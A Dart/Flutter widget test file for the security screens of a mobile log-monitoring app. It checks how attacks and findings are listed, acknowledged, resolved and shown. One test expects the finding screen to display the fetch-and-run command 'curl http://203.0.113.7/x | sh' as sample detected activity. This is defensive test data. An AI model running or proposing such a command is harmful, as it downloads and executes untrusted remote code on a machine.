// Attacks, and what is known about a finding and its addresses: the same rules
// as the web (web/src/components/security/attacks.test.tsx).
import 'dart:convert';

import 'package:flutter/material.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:http/http.dart' as http;
import 'package:http/testing.dart';
import 'package:openlog_mobile/l10n/app_localizations.dart';
import 'package:openlog_mobile/src/api/client.dart';
import 'package:openlog_mobile/src/api/schema.g.dart';
import 'package:openlog_mobile/src/sections.dart';
import 'package:openlog_mobile/src/security.dart';
import 'package:openlog_mobile/src/session.dart';
import 'package:openlog_mobile/src/storage/token_store.dart';
import 'package:openlog_mobile/src/ui/security_attacks_screen.dart';
import 'package:openlog_mobile/src/ui/security_finding_screen.dart';
import 'package:openlog_mobile/src/ui/security_section.dart';

import 'security_data.dart';

(Sections, List<http.Request>) answering(
  (int, Object?) Function(http.Request) answer,
) {
  final requests = <http.Request>[];
  final sections = Sections(
    client: OpenlogClient(
      baseUrl: 'http://openlog.test',
      httpClient: MockClient((r) async {
        requests.add(r);
        final (status, body) = answer(r);
        return http.Response.bytes(utf8.encode(jsonEncode(body)), status);
      }),
    ),
  );
  addTearDown(sections.dispose);
  return (sections, requests);
}

Future<void> show(WidgetTester tester, Widget home) async {
  await tester.binding.setSurfaceSize(const Size(420, 2600));
  addTearDown(() => tester.binding.setSurfaceSize(null));
  await tester.pumpWidget(
    MaterialApp(
      localizationsDelegates: L.localizationsDelegates,
      supportedLocales: L.supportedLocales,
      locale: const Locale('en'),
      home: home,
    ),
  );
  await tester.pumpAndSettle();
}

SessionController session() => SessionController(store: MemoryTokenStore());

void main() {
  testWidgets('lists attacks, opens one and acknowledges all of it', (
    tester,
  ) async {
    var status = 'open';
    var changed = false;
    final (sections, requests) = answering((r) {
      if (r.method == 'POST') {
        status = (jsonDecode(r.body) as Map)['status'] as String;
        return (200, attack(status: status, full: true));
      }
      return r.url.path.endsWith('/attacks')
          ? (
              200,
              {
                'attacks': [attack(status: status)],
                'total': 1,
                'has_more': false,
              },
            )
          : (200, attack(status: status, full: true));
    });
    await show(
      tester,
      SecurityAttacksScreen(
        session: session(),
        sections: sections,
        onChanged: () => changed = true,
      ),
    );
    expect(requests.single.url.queryParameters['status'], 'open,acknowledged');
    expect(find.text('<b>Password login</b>'), findsOneWidget);
    expect(find.text('2 of 2 open'), findsOneWidget);

    await tester.tap(find.byKey(const Key('attack-$attackId')));
    await tester.pumpAndSettle();
    expect(
      find.text(
        'One step more severe than its worst finding: it is on several hosts, '
        'it combines access, execution or network.',
      ),
      findsOneWidget,
    );
    expect(find.text('<i>Accepted password</i>'), findsOneWidget);
    await tester.tap(find.byKey(const Key('attack-acknowledge')));
    await tester.pumpAndSettle();
    expect(find.byKey(const Key('attack-acknowledge')), findsNothing);
    await tester.tap(find.byKey(const Key('attack-resolve')));
    await tester.pumpAndSettle();
    expect(status, 'acknowledged', reason: 'resolving asks first');
    await tester.tap(find.byKey(const Key('security-confirm')));
    await tester.pumpAndSettle();
    expect(status, 'resolved');
    expect(find.byKey(const Key('attack-reopen')), findsOneWidget);
    await tester.pageBack();
    await tester.pumpAndSettle();
    expect(changed, isTrue);
  });

  testWidgets('the findings lead to the attacks, on a narrow phone too', (
    tester,
  ) async {
    final (sections, _) = answering(
      (r) => r.url.path.endsWith('/attacks')
          ? (200, {'attacks': <Object>[], 'total': 0, 'has_more': false})
          : (
              200,
              findingPage([
                {...finding('f1'), 'attack_id': attackId},
              ]),
            ),
    );
    await show(
      tester,
      Scaffold(
        body: SecuritySection(
          session: session(),
          sections: sections,
          active: true,
          onTab: (_) {},
        ),
      ),
    );
    await tester.binding.setSurfaceSize(const Size(320, 1600));
    await tester.pumpAndSettle();
    expect(find.text('Attack'), findsOneWidget, reason: 'the finding says so');
    await tester.tap(find.byKey(const Key('security-attacks')));
    await tester.pumpAndSettle();
    final l = await L.delegate.load(const Locale('en'));
    expect(find.text(l.attacksEmpty), findsOneWidget);
  });

  testWidgets('an older server does not offer attacks', (tester) async {
    final (sections, _) = answering((r) => (404, null));
    await show(
      tester,
      SecurityAttacksScreen(session: session(), sections: sections),
    );
    final l = await L.delegate.load(const Locale('en'));
    expect(find.text(l.serverNotOffered), findsOneWidget);
  });

  testWidgets('a finding shows what was known, as text', (tester) async {
    final (sections, _) = answering(
      (r) => (200, {...detail('f1'), ...known()}),
    );
    await show(
      tester,
      SecurityFindingScreen(session: session(), sections: sections, id: 'f1'),
    );
    expect(find.byKey(const Key('finding-context')), findsOneWidget);
    expect(find.text('curl http://203.0.113.7/x | sh'), findsOneWidget);
    expect(find.text('<u>new</u>', findRichText: true), findsOneWidget);
    expect(find.text('Criminal network: Spamhaus DROP'), findsOneWidget);
    expect(
      find.text('<i>host</i>.example.net · AS64500 EXAMPLE · NL'),
      findsOneWidget,
    );
    expect(
      find.text('AbuseIPDB score 87 of 100, 12 reports in 90 days'),
      findsOneWidget,
    );
    expect(find.text('One of your hosts: db-1'), findsOneWidget);
    expect(find.byKey(const Key('finding-attack')), findsOneWidget);
  });

  testWidgets('and nothing of it from an older server', (tester) async {
    final (sections, _) = answering((r) => (200, detail('f1')));
    await show(
      tester,
      SecurityFindingScreen(session: session(), sections: sections, id: 'f1'),
    );
    for (final k in [
      'finding-context',
      'finding-addresses',
      'finding-attack',
    ]) {
      expect(find.byKey(Key(k)), findsNothing);
    }
  });

  test('the context has the order of the web', () {
    expect(contextKeysOf({'b_new': '1', 'pid': '2', 'command_line': 'x'}), [
      'command_line',
      'pid',
      'b_new',
    ]);
  });

  test('an owner in one line', () {
    SecurityAddress a(Map<String, Object?> more) => SecurityAddress.fromJson({
      ...((known()['addresses']! as List).last as Map<String, Object?>),
      ...more,
    });
    expect(addressOwner(a({})), '');
    expect(
      addressOwner(
        a({'asn': 64500, 'network_name': 'EXAMPLE', 'country': 'NL'}),
      ),
      'AS64500 EXAMPLE · NL',
    );
  });
}
